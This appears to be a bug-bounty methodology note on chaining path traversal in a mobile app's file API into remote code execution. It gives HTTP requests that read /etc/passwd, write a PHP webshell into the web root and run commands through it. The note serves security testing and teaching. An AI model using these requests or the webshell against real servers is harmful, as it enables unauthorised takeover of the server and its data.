# Mobile Cloud File API Read/Write Traversal to RCE via Webshell Upload

## Overview

Mobile app backends expose unified file storage API — read/write/check via single endpoint distinguished by `method` param. Unsanitized `path` param → directory traversal. `readFile` and `writeFile` are same endpoint, same `path` — read-traversal pivots directly to write-primitive. PHP server + write to web root = RCE.

Severity: **P1 — RCE**

---

## Indicators of Vulnerability

- Mobile app talks to cloud file storage backend
- API exposes `method` param: `readFile`, `writeFile`, `checkIfFileExists`, `deleteFile`, `downloadFile`
- `path`/`filename` user-supplied, not validated/canonicalized
- Mobile traffic reveals undocumented API methods not in web UI

---

## Exploitation Methodology

1. **`checkIfFileExists`** — probe target path before read/write.
2. **`readFile`** — confirm traversal with known file (`/etc/passwd`).
3. **`writeFile`** — same traversal path writes PHP shell into web root.

Target path: `/api/` subdir reliable if file API reachable there — guaranteed web-accessible.

---

## Example Requests

### Step 1: Confirm path traversal

```http
POST /api/file HTTP/1.1
Host: target.example.com
Content-Type: application/x-www-form-urlencoded

method=readFile&path=../../../../etc/passwd
```

### Step 2: Upload PHP webshell via writeFile

```http
POST /api/file HTTP/1.1
Host: target.example.com
Content-Type: application/x-www-form-urlencoded

method=writeFile&path=../../../../var/www/html/api/da.php&contents=<?php system($_GET['cmd']); ?>
```

HTTP 200 → file written.

### Step 3: Execute commands

```http
GET /api/da.php?cmd=id HTTP/1.1
Host: target.example.com

# uid=33(www-data) gid=33(www-data) groups=33(www-data)
```

---

## Key Takeaways

- **Read+write share same vulnerable param.** Same traversal reads `/etc/passwd` and writes shell — no extra bypass needed.
- **Mobile APIs under-hardened.** Devs assume client validates → server-side validation omitted. Always proxy mobile traffic through Caido.
- **Param names to test:** `method`, `path`, `filename`, `contents`, `action`, `file`, `filepath`.
- **Method values to enumerate:** `readFile`, `writeFile`, `deleteFile`, `uploadFile`, `downloadFile`, `checkIfFileExists`, `listFiles`.
- **Third-party hosting ≠ out of scope.** Vendor controls API config + business logic = responsible regardless of host.
